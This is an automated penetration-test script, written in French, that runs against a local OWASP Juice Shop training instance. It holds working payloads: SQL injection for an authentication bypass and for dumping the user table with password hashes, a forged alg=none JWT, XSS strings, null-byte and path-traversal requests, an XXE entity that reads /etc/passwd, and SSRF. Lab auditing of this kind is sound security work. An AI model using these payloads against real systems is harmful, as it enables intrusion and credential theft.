"""Audit de sécurité réel — OWASP Juice Shop (laboratoire local).

Toutes les requêtes ciblent http://127.0.0.1:3000 (instance locale, liée à la
boucle locale). Chaque échange est enregistré dans ../evidence/.
Usage : python3 run_audit.py
"""
import http.client
import json
import os
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests

from audit_lib import (BASE, EVID, Audit, cvss31, forge_jwt_none, jwt_parts, now)

A = Audit()
S = requests.Session()

SEC_HEADERS = [
    "Content-Security-Policy", "Strict-Transport-Security", "X-Content-Type-Options",
    "X-Frame-Options", "Referrer-Policy", "Permissions-Policy",
    "Cross-Origin-Opener-Policy", "Cross-Origin-Resource-Policy",
]

state = {}


# --------------------------------------------------------------------------- #
# 0. Mise en place : deux comptes utilisateurs distincts
# --------------------------------------------------------------------------- #
def setup():
    print("\n===== MISE EN PLACE : création de deux comptes =====")
    rnd = uuid.uuid4().hex[:6]
    users = {}
    for key, qid, ans in (("A", 1, "alpha"), ("B", 2, "bravo")):
        email = f"auditeur.{key.lower()}.{rnd}@example.com"
        pwd = "Passw0rd!2026"
        r = S.post(BASE + "/api/Users/", json={
            "email": email, "password": pwd, "passwordRepeat": pwd,
            "securityQuestion": {"id": qid, "answer": ans}}, timeout=20)
        assert r.status_code in (200, 201), r.text
        uid = r.json()["data"]["id"]
        r2 = S.post(BASE + "/rest/user/login", json={"email": email, "password": pwd}, timeout=20)
        assert r2.status_code == 200, r2.text
        auth = r2.json()["authentication"]
        users[key] = {"email": email, "pwd": pwd, "uid": uid, "token": auth["token"],
                      "bid": auth["bid"], "answer": ans}
        print(f"  compte {key} : id={uid} email={email} basket={auth['bid']}")
    state["users"] = users
    return users


def auth(key):
    return {"Authorization": "Bearer " + state["users"][key]["token"]}


# --------------------------------------------------------------------------- #
# 1. En-têtes de sécurité
# --------------------------------------------------------------------------- #
def t01_headers():
    print("\n===== T01 — En-têtes de sécurité =====")
    for path, label in (("/", "page d'accueil"), ("/api/Products/", "API produits")):
        r = S.get(BASE + path, timeout=20)
        present = [h for h in SEC_HEADERS if h in r.headers]
        missing = [h for h in SEC_HEADERS if h not in r.headers]
        A.rec("T01", f"en-tetes {label}", r,
              observation="présents=%s | absents=%s" % (present, missing),
              verdict="NON CONFORME" if missing else "CONFORME",
              owasp="A02:2025 Security Misconfiguration")
    r = S.get(BASE + "/", timeout=20)
    A.note("T01", "bannière serveur",
           "En-tête Server : %s | X-Powered-By : %s" % (r.headers.get("Server", "absent"),
                                                         r.headers.get("X-Powered-By", "absent")),
           verdict="CONFORME" if "Server" not in r.headers else "À VÉRIFIER")


# --------------------------------------------------------------------------- #
# 2. Politique d'inscription, mass assignment, énumération
# --------------------------------------------------------------------------- #
def t02_registration():
    print("\n===== T02 — Inscription : politique de mot de passe, mass assignment =====")
    rnd = uuid.uuid4().hex[:6]
    r = S.post(BASE + "/api/Users/", json={
        "email": f"faible.{rnd}@example.com", "password": "1", "passwordRepeat": "1",
        "securityQuestion": {"id": 3, "answer": "x"}}, timeout=20)
    A.rec("T02", "inscription mot de passe faible", r,
          observation=f"mot de passe '1' accepté ? status={r.status_code}",
          verdict="VULNÉRABLE" if r.status_code in (200, 201) else "CONFORME",
          owasp="A07:2025 Authentication Failures")

    r = S.post(BASE + "/api/Users/", json={
        "email": f"massassign.{rnd}@example.com", "password": "Passw0rd!2026",
        "passwordRepeat": "Passw0rd!2026", "securityQuestion": {"id": 3, "answer": "x"},
        "role": "admin"}, timeout=20)
    role = (r.json().get("data", {}) or {}).get("role") if r.status_code in (200, 201) else None
    A.rec("T02", "mass assignment role admin", r,
          observation=f"champ 'role':'admin' accepté ? rôle retourné={role}",
          verdict="VULNÉRABLE" if role == "admin" else "CONFORME",
          owasp="API3:2023 Broken Object Property Level Authorization")

    r = S.post(BASE + "/api/Users/", json={
        "email": state["users"]["A"]["email"], "password": "Passw0rd!2026",
        "passwordRepeat": "Passw0rd!2026", "securityQuestion": {"id": 1, "answer": "x"}}, timeout=20)
    A.rec("T02", "inscription email deja utilise", r,
          observation="le message d'erreur révèle-t-il l'existence du compte ?",
          verdict="VULNÉRABLE" if r.status_code >= 400 else "CONFORME",
          owasp="A07:2025 Authentication Failures")


# --------------------------------------------------------------------------- #
# 3. Authentification : énumération, question secrète, limitation de débit
# --------------------------------------------------------------------------- #
def t03_auth():
    print("\n===== T03 — Authentification =====")
    ua = state["users"]["A"]
    r1 = S.post(BASE + "/rest/user/login", json={"email": ua["email"], "password": "mauvais"}, timeout=20)
    r2 = S.post(BASE + "/rest/user/login", json={"email": "inconnu.zzz@example.com", "password": "mauvais"}, timeout=20)
    A.rec("T03", "login mot de passe errone", r1,
          observation=f"message='{r1.text[:80]}'", account="A",
          verdict="VULNÉRABLE" if r1.status_code != r2.status_code or r1.text != r2.text else "CONFORME",
          owasp="A07:2025 Authentication Failures")
    A.rec("T03", "login email inconnu", r2,
          observation=f"message='{r2.text[:80]}' — comparaison avec le cas précédent",
          verdict="VULNÉRABLE" if r1.status_code != r2.status_code or r1.text != r2.text else "CONFORME",
          owasp="A07:2025 Authentication Failures")

    r = S.get(BASE + "/rest/user/security-question", params={"email": "admin@juice-sh.op"}, timeout=20)
    A.rec("T03", "question secrete d'un tiers", r,
          observation="la question de sécurité de l'administrateur est-elle divulguée sans authentification ?",
          verdict="VULNÉRABLE" if r.status_code == 200 and r.json().get("question") else "CONFORME",
          owasp="A07:2025 Authentication Failures")

    codes = []
    t0 = time.time()
    for i in range(15):
        rr = S.post(BASE + "/rest/user/login", json={"email": ua["email"], "password": f"essai{i}"}, timeout=20)
        codes.append(rr.status_code)
    dt = time.time() - t0
    last = S.post(BASE + "/rest/user/login", json={"email": ua["email"], "password": "essai-final"}, timeout=20)
    A.rec("T03", "limitation des tentatives", last,
          observation=f"15 échecs en {dt:.1f}s -> codes={set(codes)} ; aucun 429 ?",
          verdict="VULNÉRABLE" if 429 not in codes else "CONFORME",
          owasp="A07:2025 / API4:2023 Unrestricted Resource Consumption")


# --------------------------------------------------------------------------- #
# 4. JWT : contenu, signature, algorithme none, cookie
# --------------------------------------------------------------------------- #
def t04_jwt():
    print("\n===== T04 — Jetons JWT =====")
    ua = state["users"]["A"]
    parts = jwt_parts(ua["token"])
    payload = parts.get("payload", {})
    data = payload.get("data", {}) if isinstance(payload, dict) else {}
    has_hash = bool(data.get("password"))
    A.note("T04", "contenu du JWT",
           f"header={parts.get('header')} | champs data={list(data.keys())} | "
           f"durée de validité={payload.get('exp', 0) - payload.get('iat', 0)} s",
           verdict="VULNÉRABLE" if has_hash else "CONFORME",
           owasp="A04:2025 Cryptographic Failures / A07:2025",
           extra={"jwt_payload_keys": list(data.keys()), "password_hash_in_token": has_hash})

    forged = forge_jwt_none({"data": {"id": 1, "email": "admin@juice-sh.op", "role": "admin"},
                             "iat": int(time.time()), "exp": int(time.time()) + 3600})
    r = S.get(BASE + "/rest/user/whoami", headers={"Authorization": "Bearer " + forged}, timeout=20)
    body = r.json() if r.headers.get("Content-Type", "").startswith("application/json") else {}
    user = (body or {}).get("user", {}) or {}
    A.rec("T04", "jwt algorithme none", r,
          observation=f"jeton forgé (alg=none, signature vide) accepté ? user={user.get('email')}",
          verdict="VULNÉRABLE" if user.get("email") == "admin@juice-sh.op" else "NON CONFIRMÉ",
          owasp="A07:2025 Authentication Failures")

    r = S.get(BASE + f"/rest/basket/{ua['bid']}", cookies={"token": ua["token"]}, timeout=20)
    A.rec("T04", "auth par cookie", r,
          observation="le serveur accepte-t-il le jeton uniquement via un cookie (sans en-tête Authorization) ?",
          verdict="VULNÉRABLE" if r.status_code == 200 else "CONFORME",
          owasp="A07:2025 Authentication Failures")

    r = S.get(BASE + "/rest/user/logout", headers=auth("A"), timeout=20)
    r2 = S.get(BASE + f"/rest/basket/{ua['bid']}", headers=auth("A"), timeout=20)
    A.rec("T04", "reutilisation du jeton apres logout", r2,
          observation="après /rest/user/logout, le jeton reste-t-il valide ?",
          verdict="VULNÉRABLE" if r2.status_code == 200 else "CONFORME",
          owasp="A07:2025 Authentication Failures", account="A")


# --------------------------------------------------------------------------- #
# 5. Contrôle d'accès : BOLA (objets) et BFLA (fonctions)
# --------------------------------------------------------------------------- #
def t05_access_control():
    print("\n===== T05 — Contrôle d'accès (BOLA / BFLA) =====")
    ua, ub = state["users"]["A"], state["users"]["B"]
    items = {}
    for key in ("A", "B"):
        r = S.post(BASE + "/api/BasketItems/", headers=auth(key),
                   json={"ProductId": 1, "BasketId": state["users"][key]["bid"], "quantity": 1}, timeout=20)
        items[key] = (r.json().get("data", {}) or {}).get("id") if r.status_code in (200, 201) else None
        print(f"  article panier {key} : id={items[key]} (status {r.status_code})")
    state["items"] = items

    r = S.get(BASE + f"/rest/basket/{ub['bid']}", headers=auth("A"), timeout=20)
    A.rec("T05", "BOLA panier d'un autre utilisateur", r,
          observation=f"A lit le panier de B (id={ub['bid']})",
          verdict="VULNÉRABLE" if r.status_code == 200 else "CONFORME", account="A",
          owasp="A01:2025 Broken Access Control / API1:2023 BOLA")

    if items["B"]:
        r = S.get(BASE + f"/api/BasketItems/{items['B']}", headers=auth("A"), timeout=20)
        A.rec("T05", "BOLA lecture article panier", r,
              observation=f"A lit l'article de panier de B (id={items['B']})",
              verdict="VULNÉRABLE" if r.status_code == 200 else "CONFORME", account="A",
              owasp="API1:2023 BOLA")
        r = S.put(BASE + f"/api/BasketItems/{items['B']}", headers=auth("A"),
                  json={"quantity": 99}, timeout=20)
        A.rec("T05", "BOLA modification article panier", r,
              observation=f"A modifie la quantité de l'article de B (id={items['B']}) -> 99",
              verdict="VULNÉRABLE" if r.status_code == 200 else "CONFORME", account="A",
              owasp="API1:2023 BOLA")

    r = S.get(BASE + f"/api/Users/{ub['uid']}", headers=auth("A"), timeout=20)
    body = r.json().get("data", {}) if r.status_code == 200 and r.text.startswith("{") else {}
    A.rec("T05", "BOLA fiche utilisateur", r,
          observation=f"A lit la fiche de B (id={ub['uid']}) ; champs retournés={list(body.keys())[:12]}",
          verdict="VULNÉRABLE" if r.status_code == 200 and body.get("email") == ub["email"] else "CONFORME",
          account="A", owasp="A01:2025 / API1:2023 BOLA")

    r = S.get(BASE + "/api/Users/", headers=auth("A"), timeout=20)
    data = r.json().get("data", []) if r.text.startswith("{") else []
    with_hash = [u for u in data if u.get("password")]
    A.rec("T05", "BFLA liste des utilisateurs", r,
          observation=f"un client accède à la liste des comptes : {len(data)} comptes, "
                      f"dont {len(with_hash)} avec hash de mot de passe exposé",
          verdict="VULNÉRABLE" if r.status_code == 200 and len(data) > 1 else "CONFORME", account="A",
          owasp="A01:2025 / API5:2023 BFLA")

    for path, label in (("/api/Complaints/", "plaintes"), ("/api/Recycles/", "recyclage"),
                        ("/api/Cards/", "cartes bancaires"), ("/api/PrivacyRequests/", "demandes RGPD"),
                        ("/api/Addresss/", "adresses")):
        r = S.get(BASE + path, headers=auth("A"), timeout=20)
        n = len(r.json().get("data", [])) if r.status_code == 200 and r.text.startswith("{") else 0
        A.rec("T05", f"BFLA endpoint {label}", r,
              observation=f"GET {path} avec un compte client -> {n} enregistrements",
              verdict="À ANALYSER" if r.status_code == 200 else "CONFORME", account="A",
              owasp="API5:2023 BFLA")

    r = S.get(BASE + "/api/Challenges/", timeout=20)
    n = len(r.json().get("data", []))
    A.rec("T05", "endpoint challenges public", r,
          observation=f"accessible sans authentification : {n} challenges décrits",
          verdict="NON CONFORME (divulgation)" if r.status_code == 200 else "CONFORME",
          owasp="A02:2025 Security Misconfiguration")


# --------------------------------------------------------------------------- #
# 6. Injection SQL
# --------------------------------------------------------------------------- #
def t06_sqli():
    print("\n===== T06 — Injection SQL =====")
    r = S.post(BASE + "/rest/user/login", json={"email": "' OR 1=1--", "password": "x"}, timeout=20)
    tok = None
    try:
        tok = r.json()["authentication"]["token"]
    except Exception:
        pass
    who = jwt_parts(tok).get("payload", {}).get("data", {}) if tok else {}
    A.rec("T06", "contournement authentification", r,
          observation=f"payload \"' OR 1=1--\" -> compte obtenu : {who.get('email')} (rôle {who.get('role')})",
          verdict="VULNÉRABLE" if r.status_code == 200 and who.get("role") == "admin" else "NON CONFIRMÉ",
          owasp="A05:2025 Injection")
    if tok:
        state["admin_token"] = tok

    ctl = S.post(BASE + "/rest/user/login", json={"email": state["users"]["A"]["email"], "password": "x"}, timeout=20)
    A.rec("T06", "temoin authentification", ctl,
          observation="requête témoin (mot de passe invalide) -> 401 attendu",
          verdict="CONFORME" if ctl.status_code == 401 else "À VÉRIFIER", owasp="A05:2025")

    r = S.get(BASE + "/rest/products/search", params={"q": "'"}, timeout=20)
    A.rec("T06", "erreur SQL recherche", r,
          observation="un guillemet simple provoque-t-il une erreur SQL exposée ?",
          verdict="VULNÉRABLE" if r.status_code >= 500 and "SQLITE" in r.text.upper() else "NON CONFIRMÉ",
          owasp="A05:2025 Injection")

    r_true = S.get(BASE + "/rest/products/search", params={"q": "apple' AND 1=1--"}, timeout=20)
    r_false = S.get(BASE + "/rest/products/search", params={"q": "apple' AND 1=2--"}, timeout=20)
    n_true = len(r_true.json().get("data", [])) if r_true.status_code == 200 else -1
    n_false = len(r_false.json().get("data", [])) if r_false.status_code == 200 else -1
    A.rec("T06", "injection booleenne vrai", r_true,
          observation=f"q=apple' AND 1=1-- -> {n_true} résultats",
          verdict="VULNÉRABLE" if n_true > 0 and n_false == 0 else "NON CONFIRMÉ", owasp="A05:2025")
    A.rec("T06", "injection booleenne faux", r_false,
          observation=f"q=apple' AND 1=2-- -> {n_false} résultats (différence = 0)",
          verdict="VULNÉRABLE" if n_true > 0 and n_false == 0 else "NON CONFIRMÉ", owasp="A05:2025")

    union = ("' UNION SELECT id,email,password,role,deluxeToken,lastLoginIp,profileImage,"
             "totpSecret,isActive FROM Users--")
    r = S.get(BASE + "/rest/products/search", params={"q": union}, timeout=20)
    data = r.json().get("data", []) if r.status_code == 200 and r.text.startswith("{") else []
    creds = [d for d in data if "@" in str(d.get("name", ""))]
    A.rec("T06", "extraction UNION des comptes", r,
          observation=f"{len(creds)} lignes de la table Users extraites (email + hash MD5 + rôle)",
          verdict="VULNÉRABLE" if creds else "NON CONFIRMÉ", owasp="A05:2025 Injection",
          extra={"rows_extracted": len(creds)})


# --------------------------------------------------------------------------- #
# 7. XSS
# --------------------------------------------------------------------------- #
def t07_xss():
    print("\n===== T07 — Cross-Site Scripting =====")
    payload = "<script>alert(1)</script>"
    r = S.get(BASE + "/rest/products/search", params={"q": payload}, timeout=20)
    reflected = payload in r.text
    A.rec("T07", "reflexion dans l'API", r,
          observation=f"charge utile renvoyée telle quelle dans la réponse JSON : {reflected} "
                      f"(Content-Type={r.headers.get('Content-Type')})",
          verdict="VULNÉRABLE (stockage/réflexion non échappée)" if reflected else "CONFORME",
          owasp="A05:2025 Injection (XSS)")

    ua = state["users"]["A"]
    stored = "<iframe src=\"javascript:alert(`xss`)\"></iframe>"
    r = S.post(BASE + "/api/Feedbacks/", headers=auth("A"),
               json={"UserId": ua["uid"], "comment": stored, "rating": 1}, timeout=20)
    A.rec("T07", "stockage commentaire XSS", r,
          observation="un commentaire contenant du HTML est-il accepté et stocké ?",
          verdict="VULNÉRABLE" if r.status_code in (200, 201) else "NON CONFIRMÉ", account="A",
          owasp="A05:2025 Injection (XSS stocké)")
    r = S.get(BASE + "/api/Feedbacks/", timeout=20)
    found = stored in r.text
    A.rec("T07", "restitution commentaire XSS", r,
          observation=f"le commentaire est restitué non échappé par l'API : {found}",
          verdict="VULNÉRABLE" if found else "CONFORME", owasp="A05:2025 Injection (XSS stocké)")

    r = S.get(BASE + "/track-result", params={"id": payload}, timeout=20)
    in_html = payload in r.text
    A.rec("T07", "track-result reflexion HTML", r,
          observation=f"la charge est-elle présente dans le HTML renvoyé par le serveur : {in_html} "
                      f"(si non : rendu côté client, à confirmer au navigateur)",
          verdict="VULNÉRABLE" if in_html else "À CONFIRMER AU NAVIGATEUR",
          owasp="A05:2025 Injection (XSS)")


# --------------------------------------------------------------------------- #
# 8. Traversée de chemin, octet nul, listing
# --------------------------------------------------------------------------- #
def raw_get(path, method="GET"):
    conn = http.client.HTTPConnection("127.0.0.1", 3000, timeout=20)
    conn.putrequest(method, path, skip_accept_encoding=True)
    conn.putheader("Host", "127.0.0.1:3000")
    conn.putheader("Connection", "close")
    conn.endheaders()
    r = conn.getresponse()
    body = r.read()
    hdrs = {k: v for k, v in r.getheaders()}
    conn.close()
    return r.status, r.reason, hdrs, body


def t08_path():
    print("\n===== T08 — Traversée de chemin / fichiers exposés =====")
    r = S.get(BASE + "/ftp/", timeout=20)
    A.rec("T08", "listing repertoire ftp", r,
          observation="le répertoire /ftp/ est-il listable publiquement ?",
          verdict="VULNÉRABLE" if r.status_code == 200 and "package.json.bak" in r.text else "CONFORME",
          owasp="A02:2025 Security Misconfiguration")

    r = S.get(BASE + "/ftp/package.json.bak", timeout=20)
    A.rec("T08", "telechargement direct bak", r,
          observation="téléchargement direct du fichier de sauvegarde (filtrage par extension)",
          verdict="CONFORME" if r.status_code in (401, 403) else "VULNÉRABLE",
          owasp="A01:2025 Broken Access Control")

    for path, label in (("/ftp/package.json.bak%00.md", "octet nul %00"),
                        ("/ftp/package.json.bak%2500.md", "octet nul %2500"),
                        ("/ftp/eastere.gg%00.md", "eastere.gg %00")):
        st, reason, hdrs, body = raw_get(path)
        A.rec_raw("T08", f"contournement {label}", "GET", path, st, reason, hdrs, body,
                  observation=f"contournement du filtre d'extension -> {st} ({len(body)} octets)",
                  verdict="VULNÉRABLE" if st == 200 and len(body) > 100 else "NON CONFIRMÉ",
                  owasp="A01:2025 / A05:2025 (Null byte)")

    for path in ("/ftp/../server.ts", "/ftp/..%2fserver.ts", "/ftp/%2e%2e/server.ts"):
        st, reason, hdrs, body = raw_get(path)
        A.rec_raw("T08", f"traversee {path}", "GET", path, st, reason, hdrs, body,
                  observation=f"tentative de remontée de répertoire -> {st}",
                  verdict="VULNÉRABLE" if st == 200 and len(body) > 100 else "CONFORME",
                  owasp="A01:2025 Broken Access Control")

    r = S.get(BASE + "/support/logs", timeout=20)
    A.rec("T08", "journaux exposes", r,
          observation="les journaux d'accès de l'application sont-ils publics ?",
          verdict="VULNÉRABLE" if r.status_code == 200 and len(r.content) > 1000 else "CONFORME",
          owasp="A02:2025 / A09:2025 Security Logging")


# --------------------------------------------------------------------------- #
# 9. XXE (upload XML)
# --------------------------------------------------------------------------- #
def t09_xxe():
    print("\n===== T09 — XXE via upload =====")
    xml = ('<?xml version="1.0" encoding="UTF-8"?>\n'
           '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n'
           '<root>&xxe;</root>\n')
    r = S.post(BASE + "/file-upload", headers=auth("A"),
               files={"file": ("xxe.xml", xml.encode(), "text/xml")}, timeout=20)
    leaked = "root:" in r.text
    A.rec("T09", "upload xml avec entite externe", r,
          observation=f"le serveur résout-il l'entité externe ? contenu de /etc/passwd dans la réponse : {leaked}",
          verdict="VULNÉRABLE" if leaked else "À VÉRIFIER (voir statut du challenge)", account="A",
          owasp="A05:2025 Injection (XXE)")


# --------------------------------------------------------------------------- #
# 10. SSRF
# --------------------------------------------------------------------------- #
class Handler(BaseHTTPRequestHandler):
    received = []

    def do_GET(self):
        Handler.received.append({"path": self.path, "ua": self.headers.get("User-Agent"),
                                 "host": self.headers.get("Host"), "ts": now()})
        png = bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010806000000"
            "1f15c4890000000a49444154789c6360000002000100fdff03000006000557bfabd40000000049454e44ae426082")
        self.send_response(200)
        self.send_header("Content-Type", "image/png")
        self.send_header("Content-Length", str(len(png)))
        self.end_headers()
        self.wfile.write(png)

    def log_message(self, *a):
        pass


def t10_ssrf():
    print("\n===== T10 — SSRF =====")
    srv = ThreadingHTTPServer(("127.0.0.1", 4444), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    time.sleep(0.4)
    try:
        r = S.post(BASE + "/profile/image/url", headers=auth("A"),
                   json={"imageUrl": "http://127.0.0.1:4444/ssrf-preuve"}, timeout=20)
        got = [x for x in Handler.received if "ssrf-preuve" in x["path"]]
        A.rec("T10", "requete serveur vers listener", r,
              observation=f"le serveur a-t-il contacté notre listener local ? {bool(got)} "
                          f"| requête reçue={got[0] if got else None}",
              verdict="VULNÉRABLE" if got else "NON CONFIRMÉ", account="A",
              owasp="A01:2025 (SSRF) / API7:2023 SSRF",
              extra={"listener_hit": got[0] if got else None})

        r2 = S.post(BASE + "/profile/image/url", headers=auth("A"),
                    json={"imageUrl": "http://127.0.0.1:3000/robots.txt"}, timeout=20)
        A.rec("T10", "ssrf vers ressource interne", r2,
              observation="le serveur récupère une ressource interne (loopback) à la demande",
              verdict="VULNÉRABLE" if r2.status_code == 200 else "NON CONFIRMÉ", account="A",
              owasp="A01:2025 (SSRF)")
    finally:
        srv.shutdown()


# --------------------------------------------------------------------------- #
# 11. Divulgation d'informations, CORS, méthodes
# --------------------------------------------------------------------------- #
def t11_disclosure():
    print("\n===== T11 — Divulgation d'informations / CORS =====")
    r = S.get(BASE + "/metrics", timeout=20)
    A.rec("T11", "endpoint metrics", r,
          observation="métriques Prometheus accessibles sans authentification",
          verdict="VULNÉRABLE" if r.status_code == 200 else "CONFORME",
          owasp="A02:2025 Security Misconfiguration")

    r = S.get(BASE + "/api-docs", timeout=20)
    A.rec("T11", "documentation api", r,
          observation="documentation de l'API accessible publiquement",
          verdict="NON CONFORME" if r.status_code == 200 else "CONFORME",
          owasp="API9:2023 Improper Inventory Management")

    r = S.post(BASE + "/rest/user/login", data="{json invalide", headers={"Content-Type": "application/json"}, timeout=20)
    A.rec("T11", "erreur json malforme", r,
          observation=f"réponse à un corps JSON malformé (status {r.status_code}) : fuite de détails ?",
          verdict="VULNÉRABLE" if r.status_code >= 500 or "Unexpected token" in r.text else "CONFORME",
          owasp="A10:2025 Mishandling of Exceptional Conditions")

    r = S.get(BASE + "/api/Orders/", headers=auth("A"), timeout=20)
    A.rec("T11", "erreur 500 commandes", r,
          observation=f"GET /api/Orders/ avec un compte client -> {r.status_code} ; la pile d'appels est-elle exposée ?",
          verdict="VULNÉRABLE" if r.status_code >= 500 and ("at " in r.text or "Error" in r.text) else "CONFORME",
          account="A", owasp="A10:2025 Mishandling of Exceptional Conditions")

    r = S.get(BASE + "/api/Products/", headers={"Origin": "https://evil.example"}, timeout=20)
    acao = r.headers.get("Access-Control-Allow-Origin")
    acac = r.headers.get("Access-Control-Allow-Credentials")
    A.rec("T11", "cors api publique", r,
          observation=f"Origin: https://evil.example -> ACAO={acao} | ACAC={acac}",
          verdict="NON CONFORME" if acao == "*" else "CONFORME",
          owasp="A02:2025 / API8:2023 Security Misconfiguration")

    r = S.options(BASE + "/rest/user/login", headers={
        "Origin": "https://evil.example", "Access-Control-Request-Method": "POST",
        "Access-Control-Request-Headers": "content-type"}, timeout=20)
    A.rec("T11", "cors preflight login", r,
          observation="réponse à la requête de pré-vérification CORS",
          verdict="NON CONFORME" if r.headers.get("Access-Control-Allow-Origin") in ("*", "https://evil.example") else "CONFORME",
          owasp="A02:2025 Security Misconfiguration")

    st, reason, hdrs, body = raw_get("/", method="TRACE")
    A.rec_raw("T11", "methode TRACE", "TRACE", "/", st, reason, hdrs, body,
              observation=f"TRACE / -> {st}", verdict="VULNÉRABLE" if st == 200 else "CONFORME",
              owasp="A02:2025 Security Misconfiguration")


# --------------------------------------------------------------------------- #
# 12. Logique métier
# --------------------------------------------------------------------------- #
def t12_business():
    print("\n===== T12 — Logique métier =====")
    ua = state["users"]["A"]
    item = (state.get("items") or {}).get("A")
    if item:
        r = S.put(BASE + f"/api/BasketItems/{item}", headers=auth("A"), json={"quantity": -5}, timeout=20)
        A.rec("T12", "quantite negative", r,
              observation="une quantité négative est-elle acceptée dans le panier ?",
              verdict="VULNÉRABLE" if r.status_code == 200 else "CONFORME", account="A",
              owasp="A06:2025 Insecure Design / API6:2023")
        r = S.get(BASE + f"/rest/basket/{ua['bid']}", headers=auth("A"), timeout=20)
        qty = None
        try:
            qty = r.json()["data"]["Products"][0]["BasketItem"]["quantity"]
        except Exception:
            pass
        A.rec("T12", "verification quantite", r,
              observation=f"quantité enregistrée côté serveur : {qty}",
              verdict="VULNÉRABLE" if qty is not None and qty < 0 else "CONFORME", account="A",
              owasp="A06:2025 Insecure Design")

    r = S.put(BASE + f"/rest/basket/{ua['bid']}/coupon/WMNSDY2019", headers=auth("A"), timeout=20)
    A.rec("T12", "coupon obsolete", r,
          observation="un coupon obsolète est-il encore accepté ?",
          verdict="VULNÉRABLE" if r.status_code == 200 else "CONFORME", account="A",
          owasp="A06:2025 Insecure Design")

    r = S.post(BASE + f"/rest/basket/{ua['bid']}/checkout", headers=auth("A"), timeout=20)
    A.rec("T12", "commande panier vide", r,
          observation="une commande est-elle créée avec un panier vide ?",
          verdict="VULNÉRABLE" if r.status_code == 200 else "CONFORME", account="A",
          owasp="A06:2025 Insecure Design")

    r = S.post(BASE + "/rest/user/reset-password",
               json={"email": state["users"]["B"]["email"], "answer": state["users"]["B"]["answer"],
                     "new": "NewPass!2026", "repeat": "NewPass!2026"}, timeout=20)
    A.rec("T12", "reinitialisation mot de passe", r,
          observation="réinitialisation sans session ni confirmation par courriel, avec la seule réponse secrète",
          verdict="VULNÉRABLE" if r.status_code == 200 else "CONFORME",
          owasp="A07:2025 Authentication Failures")


# --------------------------------------------------------------------------- #
# 13. Bilan : challenges résolus (confirmation objective)
# --------------------------------------------------------------------------- #
def t13_challenges():
    print("\n===== T13 — Bilan objectif : challenges résolus =====")
    r = S.get(BASE + "/api/Challenges/", timeout=20)
    data = r.json().get("data", [])
    solved = [c for c in data if c.get("solved")]
    with open(os.path.join(os.path.dirname(EVID), "challenges_resolus.json"), "w", encoding="utf-8") as f:
        json.dump([{"key": c.get("key"), "name": c.get("name"), "category": c.get("category"),
                    "difficulty": c.get("difficulty")} for c in solved], f, ensure_ascii=False, indent=2)
    A.note("T13", "challenges resolus",
           f"{len(solved)} challenges sur {len(data)} sont marqués résolus par l'application "
           f"(confirmation indépendante des tests)",
           verdict="CONFIRMATION", extra={"solved": [c.get("name") for c in solved]})


def main():
    for f in os.listdir(EVID):
        if f.endswith(".txt"):
            os.remove(os.path.join(EVID, f))
    setup()
    for fn in (t01_headers, t02_registration, t03_auth, t04_jwt, t05_access_control, t06_sqli,
               t07_xss, t08_path, t09_xxe, t10_ssrf, t11_disclosure, t12_business, t13_challenges):
        try:
            fn()
        except Exception as e:  # noqa
            print(f"!! {fn.__name__} : {type(e).__name__}: {e}")
            A.note(fn.__name__, "erreur d'exécution", f"{type(e).__name__}: {e}", verdict="ERREUR")
    A.save()


if __name__ == "__main__":
    main()
